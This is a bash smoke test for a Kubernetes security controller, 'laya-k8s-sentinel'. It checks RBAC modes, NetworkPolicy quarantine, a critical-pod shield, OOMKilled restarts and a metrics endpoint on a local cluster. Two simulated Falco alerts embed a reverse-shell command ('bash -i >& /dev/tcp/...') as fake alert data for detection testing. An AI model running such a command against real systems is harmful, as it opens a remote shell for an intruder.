#!/usr/bin/env bash
# End-to-end in-cluster smoke test for laya-k8s-sentinel against a local K8s cluster
# (minikube, kind, k3d, docker-desktop, colima, or rancher-desktop).
#
# Tests:
#   1. alert-only mode -> Kubernetes RBAC itself denies mutating verbs.
#   2. autonomous mode -> RBAC grants scoped permissions.
#   3. Falco reverse-shell webhook -> NetworkPolicy quarantine + pod label.
#   4. Tier-0 critical-label shield -> downgrades mutation to alert_only.
#   5. Alertmanager OOMKilled webhook -> restart_pod + IncidentRecord CRD created.
#   6. Prometheus /metrics endpoint reports incident & action counters.

set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
CHART_DIR="${ROOT_DIR}/charts/laya-sentinel"
RELEASE="laya-sentinel"
NS="autopilot-system"
DEMO_NS="demo-sentinel-smoke"
IMAGE_REPO="${IMAGE_REPO:-laya-sentinel-controller}"
SKIP_BUILD="${SKIP_BUILD:-false}"
if [[ -z "${IMAGE_TAG:-}" ]]; then
  if [[ "$SKIP_BUILD" == "true" ]]; then
    IMAGE_TAG="0.1.0"
  else
    # Unique tag per build so minikube/kind never serves a stale cached image
    IMAGE_TAG="smoke-$(date +%s)"
  fi
fi
KEEP_DEMO="${KEEP_DEMO:-false}"
ALLOW_NON_LOCAL_CLUSTER="${ALLOW_NON_LOCAL_CLUSTER:-false}"

log()  { printf "\n==> %s\n" "$*"; }
pass() { printf "  [PASS] %s\n" "$*"; }
fail() { printf "  [FAIL] %s\n" "$*" >&2; exit 1; }

cleanup() {
  if [[ "$KEEP_DEMO" != "true" ]]; then
    kubectl delete namespace "$DEMO_NS" --ignore-not-found --wait=false >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

# ---------------------------------------------------------------------------
# 0. Safety guard: prevent accidentally running drills on a remote prod cluster
# ---------------------------------------------------------------------------
CTX="$(kubectl config current-context 2>/dev/null || true)"
[[ -n "$CTX" ]] || fail "No active kubectl context found. Start minikube/kind first."

if [[ "$ALLOW_NON_LOCAL_CLUSTER" != "true" ]]; then
  case "$CTX" in
    minikube|kind-*|k3d-*|docker-desktop|colima|rancher-desktop) ;;
    *) fail "Refusing to run on non-local context '$CTX'. Set ALLOW_NON_LOCAL_CLUSTER=true to override." ;;
  esac
fi
log "Using kubectl context: $CTX"

# ---------------------------------------------------------------------------
# 1. Build & load lightweight controller image (in-process heuristic mode)
# ---------------------------------------------------------------------------
if [[ "$SKIP_BUILD" != "true" ]]; then
  log "Building ${IMAGE_REPO}:${IMAGE_TAG}"
  docker build -f "${ROOT_DIR}/sentinel/Dockerfile" -t "${IMAGE_REPO}:${IMAGE_TAG}" "${ROOT_DIR}"
  if [[ "$CTX" == "minikube" ]]; then
    log "Loading image into minikube"
    minikube image load "${IMAGE_REPO}:${IMAGE_TAG}"
  elif [[ "$CTX" == kind-* ]]; then
    kind load docker-image "${IMAGE_REPO}:${IMAGE_TAG}" --name "${CTX#kind-}"
  fi
fi

# ---------------------------------------------------------------------------
# 2. Check 1: Install in alert-only mode and verify read-only RBAC
# ---------------------------------------------------------------------------
log "Installing ${RELEASE} in alert-only mode"
helm upgrade --install "$RELEASE" "$CHART_DIR" \
  --namespace "$NS" --create-namespace \
  --set "image.repository=${IMAGE_REPO}" \
  --set "image.tag=${IMAGE_TAG}" \
  --set "image.pullPolicy=IfNotPresent" \
  --set "sentinel.mode=alert-only" \
  --set "sentinel.layaMode=inprocess" \
  --set-json "sidecarContainers=[]" \
  --set "falco.enabled=false" \
  --set "node-problem-detector.enabled=false" \
  --set "metrics-server.enabled=false" \
  --wait --timeout 120s

SA="system:serviceaccount:${NS}:${RELEASE}"
CAN_DEL_POD=$(kubectl auth can-i delete pods --as="$SA" || true)
CAN_NETPOL=$(kubectl auth can-i create networkpolicies --as="$SA" || true)
[[ "$CAN_DEL_POD" == "no" ]] || fail "alert-only SA should NOT be able to delete pods (got: $CAN_DEL_POD)"
[[ "$CAN_NETPOL" == "no" ]]  || fail "alert-only SA should NOT be able to create networkpolicies (got: $CAN_NETPOL)"
pass "alert-only RBAC blocks pod deletion and networkpolicy creation"

# ---------------------------------------------------------------------------
# 3. Check 2: Upgrade to autonomous mode and verify scoped RBAC
# ---------------------------------------------------------------------------
log "Upgrading ${RELEASE} to autonomous mode"
helm upgrade "$RELEASE" "$CHART_DIR" \
  --namespace "$NS" \
  --reuse-values \
  --set "sentinel.mode=autonomous" \
  --set "sentinel.cooldownSeconds=5" \
  --set "sentinel.watchIntervalSeconds=5" \
  --wait --timeout 120s

CAN_NETPOL_AUTO=$(kubectl auth can-i create networkpolicies --as="$SA" || true)
[[ "$CAN_NETPOL_AUTO" == "yes" ]] || fail "autonomous SA should be able to create networkpolicies (got: $CAN_NETPOL_AUTO)"
pass "autonomous RBAC grants scoped networkpolicy & workload remediation verbs"

# ---------------------------------------------------------------------------
# 4. Prepare isolated demo namespace & target workload
# ---------------------------------------------------------------------------
log "Creating sandbox namespace ${DEMO_NS} with 2-replica victim Deployment"
kubectl delete namespace "$DEMO_NS" --ignore-not-found --wait=true >/dev/null 2>&1 || true
kubectl create namespace "$DEMO_NS"
kubectl create deployment victim -n "$DEMO_NS" --image=nginx:1.27 --replicas=2
kubectl rollout status deployment/victim -n "$DEMO_NS" --timeout=120s

POD1=$(kubectl get pods -n "$DEMO_NS" -l app=victim -o jsonpath='{.items[0].metadata.name}')
POD2=$(kubectl get pods -n "$DEMO_NS" -l app=victim -o jsonpath='{.items[1].metadata.name}')
SVC_URL="http://${RELEASE}.${NS}.svc.cluster.local:8080"

in_cluster_post() {
  local path="$1"
  local payload="$2"
  kubectl run "curl-$(date +%s)-$RANDOM" -n "$DEMO_NS" --rm -i --restart=Never \
    --image=curlimages/curl:8.10.1 --quiet -- \
    curl -sS -X POST "${SVC_URL}${path}" -H "Content-Type: application/json" -d "$payload"
}

# ---------------------------------------------------------------------------
# 5. Check 3: Security Reverse Shell -> NetworkPolicy Quarantine
# ---------------------------------------------------------------------------
log "Drill 1: Simulated Falco reverse shell on ${POD1}"
RESP1=$(in_cluster_post "/webhook/falco" "{
  \"rule\": \"Terminal shell in container\",
  \"priority\": \"Critical\",
  \"output\": \"Reverse shell detected\",
  \"output_fields\": {
    \"k8s.ns.name\": \"${DEMO_NS}\",
    \"k8s.pod.name\": \"${POD1}\",
    \"proc.cmdline\": \"bash -i >& /dev/tcp/198.51.100.2/4444\",
    \"container.image.repository\": \"nginx\"
  }
}")
echo "  Response: $RESP1"
echo "$RESP1" | grep -q '"executed_action": "network_quarantine"' \
  || fail "Expected executed_action=network_quarantine"

Q_LABEL=$(kubectl get pod "$POD1" -n "$DEMO_NS" -o jsonpath='{.metadata.labels.sentinel\.laya\.io/quarantined}')
[[ "$Q_LABEL" == "true" ]] || fail "Expected sentinel.laya.io/quarantined=true on $POD1"
kubectl get networkpolicy "sentinel-quarantine-${POD1}" -n "$DEMO_NS" >/dev/null \
  || fail "Expected NetworkPolicy sentinel-quarantine-${POD1}"
pass "Reverse shell quarantined ${POD1} via NetworkPolicy without destroying forensic state"

# ---------------------------------------------------------------------------
# 6. Check 4: Tier-0 Critical Asset Shield
# ---------------------------------------------------------------------------
log "Drill 2: Tier-0 shield on critical-labeled pod ${POD2}"
kubectl label pod "$POD2" -n "$DEMO_NS" sentinel.laya.io/critical=true --overwrite >/dev/null
RESP2=$(in_cluster_post "/webhook/falco" "{
  \"rule\": \"Terminal shell in container\",
  \"priority\": \"Critical\",
  \"output\": \"Reverse shell detected on critical pod\",
  \"output_fields\": {
    \"k8s.ns.name\": \"${DEMO_NS}\",
    \"k8s.pod.name\": \"${POD2}\",
    \"proc.cmdline\": \"bash -i >& /dev/tcp/198.51.100.2/4444\",
    \"container.image.repository\": \"nginx\"
  }
}")
echo "  Response: $RESP2"
echo "$RESP2" | grep -q '"executed_action": "alert_only"' \
  || fail "Expected Tier-0 shield to downgrade action to alert_only"
Q_LABEL2=$(kubectl get pod "$POD2" -n "$DEMO_NS" -o jsonpath='{.metadata.labels.sentinel\.laya\.io/quarantined}')
[[ -z "$Q_LABEL2" ]] || fail "Critical pod ${POD2} should not have been quarantined"
pass "Tier-0 shield protected critical pod ${POD2} from Self-DoS"

# Remove critical label before Drill 3 so Ops restart_pod is allowed
kubectl label pod "$POD2" -n "$DEMO_NS" sentinel.laya.io/critical- >/dev/null

# ---------------------------------------------------------------------------
# 7. Check 5: Ops Alertmanager OOMKilled -> restart_pod + IncidentRecord CRD
# ---------------------------------------------------------------------------
log "Drill 3: Simulated Alertmanager OOMKilled alert on ${POD2}"
RESP3=$(in_cluster_post "/webhook/alertmanager" "{
  \"alerts\": [{
    \"status\": \"firing\",
    \"labels\": {
      \"alertname\": \"KubePodOOMKilled\",
      \"namespace\": \"${DEMO_NS}\",
      \"deployment\": \"victim\",
      \"pod\": \"${POD2}\"
    },
    \"annotations\": {\"summary\": \"OOMKilled exit_code=137\"}
  }]
}")
echo "  Response: $RESP3"
echo "$RESP3" | grep -q '"executed_action": "restart_pod"' \
  || fail "Expected executed_action=restart_pod for OOMKilled alert"

INC_COUNT=$(kubectl get incidentrecords -n "$DEMO_NS" --no-headers | wc -l | tr -d ' ')
[[ "$INC_COUNT" -ge 3 ]] || fail "Expected >=3 IncidentRecord CRDs in ${DEMO_NS}, got ${INC_COUNT}"
pass "OOMKilled triggered restart_pod and persisted ${INC_COUNT} IncidentRecord CRDs"

# ---------------------------------------------------------------------------
# 8. Check 6: Verify /metrics endpoint
# ---------------------------------------------------------------------------
log "Checking Prometheus /metrics endpoint"
METRICS=$(kubectl run "metrics-$(date +%s)" -n "$DEMO_NS" --rm -i --restart=Never \
  --image=curlimages/curl:8.10.1 --quiet -- curl -sS "${SVC_URL}/metrics")
echo "$METRICS" | grep -q "sentinel_incidents_total" || fail "Missing sentinel_incidents_total metric"
echo "$METRICS" | grep -q "sentinel_actions_total"   || fail "Missing sentinel_actions_total metric"
pass "Prometheus /metrics active"

log "ALL IN-CLUSTER SMOKE CHECKS PASSED"
